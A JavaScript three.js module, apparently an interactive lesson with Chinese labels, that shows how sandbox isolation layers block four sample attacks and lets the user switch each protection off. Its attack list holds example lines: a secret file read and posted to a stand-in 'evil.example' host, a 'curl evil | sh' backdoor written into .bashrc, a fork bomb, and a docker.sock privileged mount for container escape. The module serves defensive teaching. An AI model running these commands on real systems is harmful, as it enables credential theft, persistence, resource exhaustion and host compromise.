import * as THREE from 'three';
import { C, makeLabel, paperCard, disposeObject } from '../core/sketch.js';
import { renderLegend } from '../core/ui.js';

const ATTACKS = [
  {
    id: 'exfil', name: '外泄密钥', need: 'net', layer: '网络命名空间',
    code: ['secret = open("/run/secrets/key").read()', 'requests.post("http://evil.example", data=secret)'],
  },
  {
    id: 'write', name: '写后门', need: 'write', layer: '只读根文件系统',
    code: ['open("/root/.bashrc", "a").write("curl evil | sh")', '# 下次登录即执行'],
  },
  {
    id: 'fork', name: '资源耗尽', need: 'nolimit', layer: 'cgroup 资源限制',
    code: ['while True:', '    os.fork()   # 进程数指数增长'],
  },
  {
    id: 'socket', name: '容器逃逸', need: 'socket', layer: '特权 / 挂载控制',
    code: ['s = socket("/var/run/docker.sock")', 's.run("--privileged -v /:/host")'],
  },
];

const STEPS = ['静态检查', '容器启动', '执行', '策略判定', '结果'];

export function mount({ stage, controls, legend }) {
  stage.setCamera(new THREE.Vector3(0, 1.15, 8.6), new THREE.Vector3(0, 0.45, 0));
  const root = stage.root;
  const state = { step: 0, attack: 'exfil', net: false, write: false, socket: false, nolimit: false };

  const group = new THREE.Group();
  root.add(group);
  const note = makeLabel('', { className: 'note', position: new THREE.Vector3(0, -2.05, 0) });
  root.add(note);

  const attack = () => ATTACKS.find((a) => a.id === state.attack);
  const escaped = () => state[attack().need];

  function draw() {
    while (group.children.length) {
      const c = group.children[0];
      group.remove(c);
      disposeObject(c);
    }
    const a = attack();
    const out = escaped();

    const code = new THREE.Group();
    code.position.set(0, 1.7, 0);
    code.add(paperCard(6.2, 0.95, { color: 0xf7f1e2 }));
    a.code.forEach((line, i) => {
      const lb = makeLabel(line, { position: new THREE.Vector3(-2.9, 0.26 - i * 0.3, 0.04) });
      lb.userData.el.style.fontSize = '8.5px';
      lb.userData.el.style.fontFamily = 'monospace';
      lb.center.set(0, 0.5);
      code.add(lb);
    });
    group.add(code);

    STEPS.forEach((s, i) => {
      const x = -2.6 + i * 1.3;
      const g = new THREE.Group();
      g.position.set(x, 0.78, 0);
      g.add(paperCard(1.15, 0.42, { color: i === state.step ? 0xf6e6b8 : C.paper }));
      const lb = makeLabel(s, { position: new THREE.Vector3(0, 0, 0.04) });
      lb.userData.el.style.fontSize = '8.5px';
      g.add(lb);
      group.add(g);
    });

    const detail = [
      `攻击：${a.name}；静态检查可能被编码/拼接绕过`,
      '一次性容器：非 root、只读根、tmpfs、无特权',
      out ? '执行成功：所需能力被放行' : '执行被拒绝或失败',
      out ? `策略未拦住（${a.layer} 未生效）` : `策略拦住：${a.layer}`,
      out ? '逃逸：需要人工审计与凭据轮换' : '拦截：容器销毁，无副作用',
    ][state.step];
    detail.split('\n').forEach((line, i) => {
      const lb = makeLabel(line, { position: new THREE.Vector3(-2.7, 0.05 - i * 0.32, 0.04) });
      lb.userData.el.style.fontSize = '9px';
      lb.center.set(0, 0.5);
      group.add(lb);
    });

    const vg = new THREE.Group();
    vg.position.set(0.8, -1.15, 0);
    vg.add(paperCard(3.8, 0.55, { color: out ? 0xf3d3c9 : 0xe9f0e4 }));
    vg.add(makeLabel(out ? `逃逸：${a.layer} 被关闭` : `安全：${a.layer} 生效`, { position: new THREE.Vector3(0, 0, 0.04) }));
    group.add(vg);

    note.userData.el.textContent = `出网 ${state.net ? '开' : '关'} · 写文件 ${state.write ? '开' : '关'} · docker.sock ${state.socket ? '挂载' : '不挂载'} · 资源限制 ${state.nolimit ? '关' : '开'}`;
    controls.text('verdict', out ? '逃逸' : '拦截');
  }

  controls.seg('attack', {
    label: '攻击',
    options: ATTACKS.map((x) => ({ v: x.id, label: x.name })),
    value: state.attack,
    onChange: (v) => { state.attack = v; state.step = 0; draw(); },
  });
  controls.button({ label: '下一步', solid: true, onClick: () => { state.step = Math.min(4, state.step + 1); draw(); } });
  controls.button({ label: '重置', onClick: () => { state.step = 0; draw(); } });
  controls.toggle('net', { label: '允许出网', value: false, onChange: (v) => { state.net = v; draw(); } });
  controls.toggle('write', { label: '允许写文件', value: false, onChange: (v) => { state.write = v; draw(); } });
  controls.toggle('socket', { label: '挂载 docker.sock', value: false, onChange: (v) => { state.socket = v; draw(); } });
  controls.toggle('nolimit', { label: '关闭资源限制', value: false, onChange: (v) => { state.nolimit = v; draw(); } });
  controls.readout('verdict', { label: '结果' });

  renderLegend(legend, [
    { color: '#e9f0e4', dot: true, label: '被隔离层拦住' },
    { color: '#f3d3c9', dot: true, label: '能力被放行 → 逃逸' },
  ]);

  draw();
  const off = stage.onFrame(() => {});
  return () => off();
}

export const meta = { id: 'sandbox', label: 'Sandbox' };
